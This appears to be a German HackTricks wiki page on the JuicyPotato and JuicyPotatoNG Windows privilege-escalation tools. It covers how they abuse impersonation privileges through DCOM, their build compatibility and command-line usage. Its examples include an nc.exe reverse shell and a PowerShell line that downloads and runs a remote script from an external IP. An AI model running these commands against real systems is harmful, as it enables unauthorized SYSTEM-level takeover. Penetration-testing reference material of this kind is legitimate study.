# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato ist veraltet. Es funktioniert im Allgemeinen bis Windows 10 1803 / Windows Server 2016. Von Microsoft eingeführte Änderungen ab Windows 10 1809 / Server 2019 machten die ursprüngliche Technik unbrauchbar. Für diese und neuere Builds kommen moderne Alternativen wie PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato und weitere infrage. Auf der folgenden Seite findest du aktuelle Optionen und Anleitungen.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (Ausnutzen der Golden Privileges) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Eine aufgepeppte Version von_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, mit etwas Saft, d. h. **ein weiteres Tool zur lokalen Rechteausweitung von Windows-Dienstkonten zu NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Du kannst JuicyPotato hier herunterladen: [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Kurze Hinweise zur Kompatibilität

- Funktioniert zuverlässig bis Windows 10 1803 und Windows Server 2016, wenn der aktuelle Kontext über SeImpersonatePrivilege oder SeAssignPrimaryTokenPrivilege verfügt.
- Wurde durch die Härtungsmaßnahmen von Microsoft in Windows 10 1809 / Windows Server 2019 und späteren Versionen außer Kraft gesetzt. Für diese Builds solltest du die oben verlinkten Alternativen bevorzugen.

### Zusammenfassung <a href="#summary" id="summary"></a>

[**Aus der Readme von Juicy Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) und seine [Varianten](https://github.com/decoder-it/lonelypotato) nutzen die auf folgender Grundlage beruhende Rechteausweitungskette: [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [Dienst](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) mit einem MiTM-Listener auf `127.0.0.1:6666`, sofern du über die Berechtigungen `SeImpersonate` oder `SeAssignPrimaryToken` verfügst. Bei der Überprüfung eines Windows-Builds fanden wir eine Konfiguration vor, in der `BITS` absichtlich deaktiviert und Port `6666` belegt war.

Wir beschlossen, [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) zu bewaffnen: **Begrüßt Juicy Potato**.

> Die Theorie wird in [Rotten Potato – Rechteausweitung von Dienstkonten zu SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) erläutert. Folge außerdem der Link- und Quellenkette.<sup>[[4]](#references)</sup>

Neben `BITS` lassen sich mehrere COM-Server missbrauchen. Sie müssen lediglich:

1. vom aktuellen Benutzer instanziiert werden können, normalerweise einem „Dienstbenutzer“ mit Impersonierungsberechtigungen
2. die Schnittstelle `IMarshal` implementieren
3. als Benutzer mit erhöhten Rechten ausgeführt werden (SYSTEM, Administrator, …)

Nach einigen Tests haben wir eine umfangreiche Liste [interessanter CLSIDs](http://ohpe.it/juicy-potato/CLSID/) erstellt und auf mehreren Windows-Versionen getestet.

### Saftige Details <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato ermöglicht Folgendes:<sup>[[1]](#references)</sup>

- **Ziel-CLSID** _Wähle eine beliebige CLSID aus._ [_Hier_](http://ohpe.it/juicy-potato/CLSID/) _findest du die nach Betriebssystem geordnete Liste._
- **COM-Listening-Port** _Lege den gewünschten COM-Listening-Port fest (anstelle des fest einprogrammierten, gemarshallten Ports 6666)._
- **COM-Listening-IP-Adresse** _Binde den Server an eine beliebige IP-Adresse._
- **Prozesserstellungsmodus** _Je nach Berechtigungen des impersonierten Benutzers kannst du Folgendes auswählen:_
  - `CreateProcessWithToken` (erfordert `SeImpersonate`)
  - `CreateProcessAsUser` (erfordert `SeAssignPrimaryToken`)
  - `both`
- **Zu startender Prozess** _Starte eine ausführbare Datei oder ein Skript, wenn der Exploit erfolgreich ist._
- **Prozessargumente** _Passe die Argumente des gestarteten Prozesses an._
- **RPC-Serveradresse** _Für ein unauffälliges Vorgehen kannst du dich bei einem externen RPC-Server authentifizieren._
- **RPC-Serverport** _Nützlich, wenn du dich bei einem externen Server authentifizieren möchtest und die Firewall Port `135` blockiert …_
- **TEST-Modus** _Vor allem zu Testzwecken, etwa zum Testen von CLSIDs. Dabei wird das DCOM-Objekt erstellt und der Benutzer des Tokens ausgegeben. Siehe_ [_hier zum Testen_](http://ohpe.it/juicy-potato/Test/)

### Verwendung <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Abschließende Gedanken <a href="#final-thoughts" id="final-thoughts"></a>

[**Aus der Readme von Juicy-Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Wenn der Benutzer über die Berechtigung `SeImpersonate` oder `SeAssignPrimaryToken` verfügt, bist du **SYSTEM**.

Es ist nahezu unmöglich, den Missbrauch all dieser COM-Server zu verhindern. Man könnte erwägen, die Berechtigungen dieser Objekte über `DCOMCNFG` zu ändern – aber viel Glück dabei, das wird eine Herausforderung.

Die eigentliche Lösung besteht darin, vertrauliche Konten und Anwendungen zu schützen, die unter den Konten `* SERVICE` ausgeführt werden. Das Deaktivieren von `DCOM` würde diesen Exploit zwar sicherlich verhindern, könnte aber schwerwiegende Auswirkungen auf das zugrunde liegende Betriebssystem haben.

Von: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="juicypotatong-2022"></span>JuicyPotatoNG (2022 und später)

JuicyPotatoNG führt eine lokale Rechteausweitung im Stil von JuicyPotato auf modernen Windows-Systemen wieder ein und kombiniert dazu:<sup>[[2]](#references)</sup>
- DCOM-OXID-Auflösung zu einem lokalen RPC-Server an einem ausgewählten Port, wodurch der alte, fest codierte Listener auf 127.0.0.1:6666 umgangen wird.
- Einen SSPI-Hook zum Abfangen und Impersonieren der eingehenden SYSTEM-Authentifizierung, ohne RpcImpersonateClient zu benötigen. Dadurch wird auch CreateProcessAsUser möglich, wenn nur SeAssignPrimaryTokenPrivilege vorhanden ist.
- Tricks, um DCOM-Aktivierungsbeschränkungen zu erfüllen (z. B. die frühere Anforderung der INTERACTIVE-Gruppe bei der Verwendung der Klassen PrintNotify / ActiveX Installer Service).

Wichtige Hinweise (Verhaltensänderungen zwischen Builds):<sup>[[2]](#references)</sup>
- September 2022: Die ursprüngliche Technik funktionierte auf unterstützten Windows-10-/11- und Server-Zielsystemen mit dem „INTERACTIVE-Trick“.
- Update der Autoren vom Januar 2023: Microsoft hat den INTERACTIVE-Trick später blockiert. Eine andere CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) ermöglicht die Ausnutzung erneut, laut ihrem Beitrag jedoch nur unter Windows 11 / Server 2022.

Grundlegende Verwendung (weitere Optionen finden Sie in der Hilfe):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Wenn Sie Windows 10 1809 / Server 2019 als Ziel haben, wo das klassische JuicyPotato gepatcht ist, verwenden Sie vorzugsweise die oben verlinkten Alternativen (RoguePotato, PrintSpoofer, EfsPotato/GodPotato usw.). NG kann je nach Build und Dienststatus in bestimmten Fällen geeignet sein.

## <span class="translation-source-anchor" id="examples"></span>Beispiele

Hinweis: Besuchen Sie [diese Seite](https://ohpe.it/juicy-potato/CLSID/), um eine Liste geeigneter CLSIDs zu erhalten.

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Eine Reverse-Shell mit nc.exe öffnen

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>PowerShell-Reverse-Shell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Eine neue CMD starten (wenn Sie RDP-Zugriff haben)

![PowerShell-Reverse-Shell – Eine neue CMD starten (wenn Sie RDP-Zugriff haben): Eine neue CMD starten (wenn Sie RDP-Zugriff haben)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Probleme mit CLSIDs

Oft funktioniert die von JuicyPotato verwendete Standard-CLSID **nicht** und der Exploit schlägt fehl. In der Regel sind mehrere Versuche nötig, um eine **funktionierende CLSID** zu finden. Um eine Liste der CLSIDs zu erhalten, die Sie für ein bestimmtes Betriebssystem testen können, besuchen Sie diese Seite:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**CLSID überprüfen**

Zunächst benötigen Sie neben juicypotato.exe noch einige ausführbare Dateien.

Laden Sie [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) herunter und laden Sie das Skript in Ihre PS-Sitzung. Laden Sie außerdem [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1) herunter und führen Sie es aus. Das Skript erstellt eine Liste möglicher CLSIDs zum Testen.

Laden Sie dann [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)herunter (ändern Sie den Pfad zur CLSID-Liste und zur ausführbaren Datei von juicypotato) und führen Sie die Datei aus. Sie versucht nacheinander alle CLSIDs; **wenn sich die Portnummer ändert, bedeutet das, dass die CLSID funktioniert hat**.

**Überprüfen Sie** die funktionierenden CLSIDs **mit dem Parameter -c**

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Juicy Potato: README (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [JuicyPotato eine zweite Chance geben: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Juicy Potato: Projektseite (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato – Rechteausweitung von Dienstkonten zu SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
